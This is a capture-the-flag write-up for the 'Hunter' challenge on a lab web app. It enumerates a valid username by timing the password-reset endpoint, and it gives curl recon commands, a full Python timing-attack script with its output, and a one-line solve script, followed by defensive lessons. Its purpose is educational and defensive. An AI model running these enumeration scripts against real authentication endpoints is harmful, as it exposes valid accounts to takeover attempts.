# Write-ups
My amateur but hopefully easy to understand writeups for challenges.

- [Hunter (Easy) - Username Enumeration Challenge (HackSmarter.org)](Hunter-challenge.md)
# Hunter (Easy) - Username Enumeration Challenge Walkthrough

**Challenge Source:** [hacksmarter.org](https://hacksmarter.org)  
**Created by:** Tyler Ramsby  
**Writeup by:** seasirbrooks  
**Challenge Name:** Hunter  
**Difficulty:** Easy  
**Target IP:** 10.1.34.70  
**Key Skill:** Timing-based username enumeration  

---

## Challenge Overview

**Objective:**  
Identify a valid username from a provided list for a web application login portal.

---

## Step-by-Step Solution

### Step 1: Understanding the Challenge

Upon connecting via VPN and accessing the target, we discover a login portal with two main endpoints:

- `/login` — Main authentication page
- `/reset` — Password reset functionality

We're provided with `usernames.txt`, containing 301 common first names.

---

### Step 2: Initial Reconnaissance

Examine what we're dealing with:

```bash
curl -I http://10.1.34.70
```
_Result:_ Server is running Werkzeug/3.1.4 (Python Flask application)

Check the login form structure:

```bash
curl -s http://10.1.34.70 | grep -i "form\|username\|password"
```

**Key Findings:**  
- Login form posts to `/login` with `username` and `password` fields  
- Password reset form posts to `/reset` with only a `username` field  
- Generic success message: *"If an account matches that username, a reset link has been sent..."*

---

### Step 3: Testing for Basic Username Enumeration

Submit different usernames and compare responses:

```bash
# Test valid-looking username
curl -s -X POST http://10.1.34.70/login -d "username=james&password=test" | wc -c

# Test obviously invalid username
curl -s -X POST http://10.1.34.70/login -d "username=invaliduser999&password=test" | wc -c
```

**Result:**  
Both return an identical response size (1993 bytes) and content. The application implements proper security—no information leakage through the response contents!

---

### Step 4: The Key Insight — Timing-Based Enumeration

When content analysis fails, focus on timing differences:

- **Invalid usernames:**  
  - Server quickly returns a generic message  
  - No database/crypto operations needed

- **Valid usernames:**  
  - Server verifies that the username exists (database query)  
  - May generate password reset tokens  
  - Performs cryptographic operations  
  - May simulate email queue ops  
  - **Noticeably slower response!**

---

### Step 5: Implementing the Timing Attack

The `/reset` endpoint is ideal:
1. Only requires a username (easy to script)
2. Backend does more work for valid usernames
3. Less likely to have timing-equalization protections

**Python script for measuring response times:**

```python
import urllib.request
import urllib.parse
import time
import statistics

url = "http://10.1.34.70/reset"
usernames = [line.strip() for line in open('usernames.txt')]
iterations = 50
timings = {}

for username in usernames:
    times = []
    for _ in range(iterations):
        data = urllib.parse.urlencode({"username": username}).encode()
        start = time.perf_counter()
        urllib.request.urlopen(url, data=data)
        end = time.perf_counter()
        times.append(end - start)
    avg = statistics.mean(times)
    std = statistics.stdev(times)
    timings[username] = (avg, std)
    print(f"{username}: avg {avg:.6f}s, std {std:.6f}s")

sorted_timings = sorted(timings.items(), key=lambda x: x[1][0], reverse=True)
print("\nTop 10 slowest:")
for u, t in sorted_timings[:10]:
    print(f"{u}: avg {t[0]:.6f}s, std {t[1]:.6f}s")
```

**Command:**
```bash
python3 timing_attack.py
```

---

### Step 6: Analyzing Results

**What to look for:**  
- Most usernames cluster around 0.26–0.30 seconds  
- **One outlier:**  
  - `joey` at **1.083398s** avg  
  - Std dev 0.062715s (consistent)

**Top 10 slowest results:**

```
joey: avg 1.083398s, std 0.062715s     ← CLEAR OUTLIER!
samuel: avg 0.322788s, std 0.105817s
ralph: avg 0.311049s, std 0.091316s
johnny: avg 0.309522s, std 0.111160s
douglas: avg 0.307914s, std 0.097357s
...
```

---

### Step 7: Verification and Submission

The valid username is clearly **joey** (3–4x slower, with consistent timing).  

**Final answer:**  
```
joey
```

---

## Key Takeaways

### Why This Works

1. **Timing side-channel attacks** exploit processing time differences for valid/invalid inputs
2. **Password reset endpoints** often receive less security hardening than login
3. **Statistical analysis** (mean + std dev, multiple iterations) filters out network noise
4. **Valid usernames** trigger extra backend steps (DB, token, crypto, email simulation)

---

### Security Lessons

**For Defenders:**
- Implement constant-time responses for authentication endpoints
- Add artificial delays to equalize timing for valid/invalid usernames
- Use rate limiting to prevent automated attacks
- Apply timing protections to all authentication-related endpoints (not just login)

**For Pentesters:**
- Don't rely solely on content analysis—check timings and behavior!
- Test all authentication endpoints: login, reset, registration
- Use statistics (>=50 iterations) to weed out noise
- The "less protected" endpoint (reset, register) is often the weak spot

---

### Tools Used

- `curl` — for HTTP requests and initial recon
- `python3` — for precise timing, using `time.perf_counter()`
- `statistics` module — for mean and standard deviation calculations

---

## Complete Solution Command

```bash
cat > solve.py << 'EOF' && python3 solve.py
import urllib.request, urllib.parse, time, statistics
url = "http://10.1.34.70/reset"
timings = {}
for username in [line.strip() for line in open('usernames.txt')]:
    times = []
    for _ in range(50):
        data = urllib.parse.urlencode({"username": username}).encode()
        start = time.perf_counter()
        urllib.request.urlopen(url, data=data)
        times.append(time.perf_counter() - start)
    timings[username] = (statistics.mean(times), statistics.stdev(times))
winner = max(timings.items(), key=lambda x: x[1][0])
print(f"Valid username: {winner[0]} (avg: {winner[1][0]:.6f}s, std: {winner[1][1]:.6f}s)")
EOF
```

**Output:**  
```
Valid username: joey (avg: 1.083398s, std: 0.062715s)
```

---

> _Write-up for educational use. Respect the target's terms of service and only perform testing on authorized systems._  
